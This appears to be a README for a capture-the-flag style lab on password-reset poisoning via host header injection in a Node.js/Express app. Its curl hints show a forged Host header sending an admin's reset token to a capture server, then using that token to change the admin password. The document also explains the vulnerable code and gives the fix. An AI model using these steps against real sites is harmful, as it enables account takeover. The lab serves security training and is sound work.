# Password Reset — Medium (Host Header Injection / Poisoning)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Medium — token is genuinely secure now; the link's domain isn't

## Real-World Context

Password Reset Poisoning via Host Header Injection is one of the most reliably paid bug classes in bug bounty — multiple public writeups document $800-$1,000+ bounties for exactly this, and MantisBT had a CVE for it as recently as February 2024. No XSS, no CSRF needed — just an unvalidated `Host` header used to build a link that gets emailed to someone else.

## Objective

The reset token is now unguessable (32 random bytes). Instead of attacking the token, attack the *link* that gets emailed to `admin` — make it point at a domain you control, capture the token when the email is "clicked," then use it for real.

Flag: `FLAG{password_reset_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8602
```
Visit: `http://localhost:8602/forgot-password`

A companion `capture-server.py` is included — this stands in for what you'd run on your own real domain (or use Burp Collaborator / a public webhook catcher for) in an actual engagement.

```bash
python3 capture-server.py 9000
```

## Tools to Use

- **Burp Suite Repeater** — intercept the `POST /forgot-password` request and add/modify the `Host` header directly (Repeater lets you edit it even though browsers normally control it).
- **The included `capture-server.py`** — stands in for your own domain/Burp Collaborator to catch the leaked token when the poisoned link is "visited."
- **curl** — `-H "Host: ..."` lets you override the Host header trivially for testing.

## Hints

1. Trigger a reset for `jdoe` normally and look at the "email" (server console) — notice the link is built using whatever `Host` you sent the request with.
2. What if you sent the `/forgot-password` request for `admin` with a `Host` header pointing somewhere you control instead of the real site?
3. Start `capture-server.py` first so you have somewhere to catch the callback, then send the poisoned request, then simulate the victim clicking the link (just curl the URL from the "email" yourself, standing in for the victim's browser).
4. The token you capture is real and valid — use it directly against the real site's `/reset-password`, not the poisoned domain.

## Curl Hints

```bash
# Terminal 1:
python3 capture-server.py 9000

# Terminal 2 — poison the link:
curl -X POST http://localhost:8602/forgot-password -H "Host: localhost:9000" -d "username=admin"
# check server console for the "email" — the link now points at localhost:9000

# Simulate the victim clicking it:
curl "http://localhost:9000/reset-password?token=<token from the email>"
# capture-server.py's terminal now shows the captured token

# Use the captured token for real:
curl -X POST http://localhost:8602/reset-password -d "token=<captured token>&newPassword=hacked456"
```

## What's Actually Happening

```js
const host = req.headers.host; // 🚨 fully client-controlled
console.log(`... http://${host}/reset-password?token=${token}`);
```
The token itself was never compromised — the *link* that carries it to the victim was hijacked. Real fix: never build absolute URLs from the `Host` header. Use a hardcoded, server-side-configured base URL, or validate `Host` against a strict allowlist before ever using it for anything security-relevant.
